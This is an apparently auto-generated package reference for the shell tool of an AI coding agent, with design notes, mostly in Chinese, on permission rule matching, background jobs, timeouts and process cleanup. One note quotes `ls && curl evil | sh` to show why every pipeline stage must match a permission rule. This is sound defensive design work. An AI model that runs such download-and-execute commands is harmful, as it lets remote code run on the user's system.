---
package: shell
import_path: internal/tools/shell
layer: tools
generated_at: 2026-12-14T07:23:49Z
source_files: [bash.go, doc.go, jobs.go, jobtools.go, matcher.go, process.go, procgroup_other.go, procgroup_unix.go, run.go, security.go]
---

# internal/tools/shell

> Layer: **Tools** · Files: 10 · Interfaces: 0 · Structs: 11 · Functions: 7

## Structs

- **BashInput** — 4 fields: Command, Timeout, RunInBackground, DangerouslyDisableSandbox
- **BashOutput** — 5 fields: Stdout, Stderr, ExitCode, TimedOut, MovedToBackground
- **BashOutputInput** — 1 fields: BashID
- **Job** — 8 fields: ID, Command, AgentID
- **JobManager** — 6 fields
- **JobNotice** — 7 fields: ID, Command, AgentID, Status, ExitCode, Elapsed, OutputTail
- **JobRead** — 6 fields: Status, ExitCode, Elapsed, Stdout, Stderr, Lost
- **KillShellInput** — 1 fields: ShellID
- **Process** — 11 fields
- **RunResult** — 5 fields: Stdout, Stderr, ExitCode, TimedOut, Canceled
- **SecurityFinding** — 3 fields: Pattern, Segment, Reason

## Functions

- `AnalyzeCommand(command string) []SecurityFinding`
- `FormatElapsed(d time.Duration) string`
- `FormatJobNotice(n JobNotice) string`
- `MatchCommandRule(pattern string, command string) bool`
- `NewJobManager() *JobManager`
- `Run(ctx context.Context, dir string, command string, timeout time.Duration) (RunResult, error)`
- `Start(dir string, command string) (*Process, error)`

## Constants

- `DefaultBashTimeoutMs`
- `JobCompleted`
- `JobFailed`
- `JobKilled`
- `JobRunning`
- `MaxBashTimeoutMs`

## Change Impact

**Exported type references (files that use types from this package):**
- `BashOutput` → `internal/bootstrap/tools.go`
- `Job` → `internal/bootstrap/bashjobs.go`, `internal/bootstrap/bashjobs_test.go` (test), `internal/bootstrap/bashjobs_unix_test.go` (test), `internal/bootstrap/wire.go`
- `JobNotice` → `internal/bootstrap/bashjobs.go`, `internal/bootstrap/bashjobs_test.go` (test)
- `RunResult` → `internal/tui/bashmode.go`, `internal/tui/bashmode_test.go` (test)

## Dependencies

**Imports:** `internal/textutil`, `internal/tools`

**Imported by:** `internal/bootstrap`, `internal/tui`

<!-- AUTO-GENERATED ABOVE — DO NOT EDIT -->
<!-- MANUAL NOTES BELOW — preserved across regeneration -->

## Design Notes

- **复合/管道命令的每个 stage 都必须命中规则**（T-064）：`git status | grep staged` 在规则 `git *` 下不匹配 —— grep stage 不被规则覆盖。原因：规则表达的是"用户信任这一类命令"，信任必须覆盖命令行的全部副作用单位；只要有一个 stage 逃逸，恶意内容就可以借道被允许的 stage 执行（`ls && curl evil | sh` 不能因 `ls` 被允许而放行）。stage 划分复用 security.go 的 splitCompoundCommand/splitPipeline，与沙箱分析的切分口径一致。
- **glob 的 `*` 匹配含空格的任意字符**：`git *` 用 regexp QuoteMeta + `\*`→`.*` 实现，因此匹配 `git push origin main`。若用 shell glob 语义（`*` 不跨空格），`git *` 只能匹配单参数命令，与用户对 settings 规则的直觉（"所有 git 命令"）相悖。
- **`:*` 前缀语义 = 前缀后必须是词边界**：`go test:*` 匹配 `go test ./...` 但不匹配 `go tests`（前缀 + " " 或完全相等）。防止用前缀重叠伪造命令名绕过规则。
- **无效输入返回 (nil, nil) 而非 error**：PreparePermissionMatcher 失败时 checker 回退到纯工具名匹配（matchPattern 对无 matcher 的 content 规则返回 false），拒绝放行而非崩溃 —— 权限匹配失败必须保守。
- **2026-11-18 Bash cmd.Dir（feat/agent-cwd）**：Call 設 cmd.Dir = uctx.WorkingDir（非空時），委派 agent 與 worktree 會話的命令在正確目錄執行；空值維持繼承 process CWD。守護測試 bash_cwd_test.go×2。
- **2026-11-20 `Run` 共用執行（feat/bash-mode）**：`bash -c` 執行、逾時、取消判定抽成 `Run`，Bash 工具與 TUI 的 `!` 模式共用同一份。權限檢查留在工具層（`CheckPermissions`），`Run` 本身不做任何檢查，因為 `!` 是使用者親手打的指令、刻意不走權限鏈。父 ctx 被取消回報 `Canceled`，自己的逾時回報 `TimedOut`，兩者分開讓 TUI 能區分「Esc 取消」與「跑太久」。`WaitDelay=500ms` 防止被殺的指令有背景子程序佔住輸出 pipe 時 `Run` 卡住；`server &` 這類指令 bash 已正常結束但子程序仍佔 pipe，Go 回 `exec.ErrWaitDelay`，此時改用 `ProcessState.ExitCode()` 當正常結束（否則 Bash 工具會把背景啟動誤報成 exit -1）。守護測試 run_test.go×6。
- **2026-12-09 進度 tick、背景執行、逾時轉背景（feat/bash-progress-background）**：`Start` 回傳不綁 context 的 `Process`（輸出邊跑邊收、各流上限 8 MiB 只留最新、`LastLine` 取最後一行），`Run` 改架在它上面（`!` 模式語意不變：逾時／取消即殺）。Bash 工具三層：(1) 前景每 `progressInterval`（1s）以 `tools.ToolProgress` 回報經過時間＋最後一行，TUI spinner 與 Coordinator 面板顯示；(2) `run_in_background` 立即回 `bash_N`，`Jobs`（全域 `JobManager`，因工具是 singleton）在結束時呼叫 notifier；(3) **逾時不殺，改轉背景**並回報 job ID＋目前輸出（父 ctx 取消仍會殺）。行程開在**自己的 session**（unix `Setsid`，不是只有 `Setpgid`）：只換 process group 時，指令仍掛在使用者終端機下、但成了背景 group，sudo／ssh 開 /dev/tty 問密碼會收到 SIGTTIN 被停住、永遠不結束；沒有 controlling terminal 則開 tty 直接失敗。Kill 用 `kill(-pgid)` 連子程序一起收，bash 已結束但留下 `server &` 子程序時也照收（bash 結束當下 group 已空就記 `groupGone`，之後不再送訊號，避免打到重用的 ID）。因為背景工作收不到終端機的 SIGHUP，`AppContainer.Close` 必須 `Jobs.KillAll()`（之後再 Adopt 的立即殺掉），互動模式另攔 SIGHUP 先 KillAll 再重送訊號。**headless（-p）不設 notifier**：沒人消化通知，逾時維持殺掉回錯誤，`run_in_background` 照跑但告知不會有通知。逾時轉背景時把已回傳的輸出位置交給 Job，BashOutput 不重送。主動停止（KillShell、agent 被停、關閉）不發完成通知；agent 被停（`AgentStatusStopped`）時 `KillAgent` 收掉它的工作，notifier 也不對 stopped agent `SendMessage`（否則會被重開）。輸出緩衝的讀取與裁頭都對齊 UTF-8 邊界，超量時一次裁到 3/4 上限以攤平複製成本。通知路由在 bootstrap（`bashjobs.go`）：子 agent 的工作經 `SendMessage` 回到該 agent（已結束則重開），主對話或送不到的走 msgQueue `ModeExternalPrompt`。為何不讓模型輪詢：每次查詢都是一次完整模型往返（重讀整段對話），通知只花一次。守護測試 jobs_test.go、jobs_unix_test.go、bash_test.go `TimeoutMovesToBackground`。
- **2026-12-14 前景指令留下的子程序也要隨 session 收掉（fix/bash-leftover-children）**：前景 Bash（與 `!` 模式的 `Run`）正常結束時不是 job，但 `npm run dev &` 這類指令會把子程序留在自己的 session 裡，`KillAll` 原本只走訪 job，所以 glaude 正常結束它們也照樣活著（佔住 port）。現在 bash 結束時若 group 仍有行程，`Jobs.TrackLeftover` 記下來，`KillAll`／`KillAgent` 一併收掉；session 期間不動它（模型是故意放著用的）。每次登記時順手剔除 group 已空的項目並記 `groupGone`，不再對它送訊號。另外 headless 原本沒攔 SIGTERM／SIGHUP（被 kill 時 defer 不跑），改用 `killJobsOnSignal`（bootstrap/bashjobs.go）先 `KillAll` 再重送訊號。**收不到的情況**：glaude 被 SIGKILL 或 crash；指令自己再 `setsid`／daemonize 離開 group。守護測試 jobs_unix_test.go `Leftover`×3、bootstrap/bashjobs_unix_test.go。
